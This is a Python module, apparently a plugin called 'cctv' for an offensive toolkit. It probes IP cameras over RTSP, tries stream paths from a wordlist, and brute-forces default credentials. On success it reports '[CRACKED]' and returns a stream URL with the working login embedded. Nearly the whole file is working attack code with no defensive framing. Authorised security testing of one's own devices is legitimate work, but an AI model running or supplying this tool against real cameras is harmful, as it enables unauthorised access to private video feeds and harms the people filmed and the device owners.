import asyncio
import base64
import pathlib
import re

META = {
    "name": "cctv",
    "category": "network",
    "description": "RTSP path discovery + default cred brute",
    "fields": [
        {"key": "target", "label": "Camera IP", "placeholder": "192.168.1.64", "required": True},
        {"key": "port", "label": "RTSP port", "default": "554"},
    ],
}

DATA = pathlib.Path(__file__).parent.parent.parent / "data"


async def _req(host, port, method, url, auth=None, timeout=4.0):
    hdr = [f"{method} rtsp://{host}:{port}{url} RTSP/1.0", "CSeq: 1",
           "User-Agent: ASTRA", "Accept: application/sdp"]
    if auth:
        hdr.append("Authorization: Basic " + base64.b64encode(auth.encode()).decode())
    raw = ("\r\n".join(hdr) + "\r\n\r\n").encode()
    try:
        r, w = await asyncio.wait_for(asyncio.open_connection(host, int(port)), timeout)
        w.write(raw)
        await w.drain()
        data = (await asyncio.wait_for(r.read(1500), timeout)).decode("utf-8", "ignore")
        w.close()
        return data
    except Exception:
        return ""


async def run(target, opts, emit):
    port = opts.get("port") or "554"
    paths = [l.strip() for l in (DATA / "rtsp_paths.txt").read_text().splitlines() if l.strip()]
    creds = [l.strip() for l in (DATA / "cam_creds.txt").read_text().splitlines() if l.strip()]

    emit(f"[*] OPTIONS probe {target}:{port}")
    opt = await _req(target, port, "OPTIONS", "/")
    if not opt:
        emit("[!] no RTSP response")
        return {"target": target, "reachable": False}

    m = re.search(r"RTSP/\d\.\d (\d+)", opt)
    emit(f"[+] server replied {m.group(1) if m else 'unknown'}")

    emit(f"[*] trying {len(paths)} paths")
    path = None
    locked = False
    for p in paths:
        r = await _req(target, port, "DESCRIBE", p)
        mm = re.search(r"RTSP/\d\.\d (\d+)", r)
        if not mm:
            continue
        if mm.group(1) == "200":
            emit(f"  [OPEN] {p} - no auth")
            path = p
            break
        if mm.group(1) == "401":
            emit(f"  [AUTH] {p} - locked")
            path = p
            locked = True
            break

    if not path:
        emit("[-] no valid path")
        return {"target": target, "reachable": True, "streams": []}

    if locked:
        emit(f"[*] brute {len(creds)} default creds")
        for c in creds:
            r = await _req(target, port, "DESCRIBE", path, auth=c)
            head = r.split("\r\n")[0] if r else ""
            if " 200 " in head:
                emit(f"  [CRACKED] {c}")
                return {"target": target, "creds": c,
                        "url": f"rtsp://{c}@{target}:{port}{path}"}
            emit(f"  [-] {c}")
        return {"target": target, "streams": [path], "creds": None}

    return {"target": target, "url": f"rtsp://{target}:{port}{path}"}
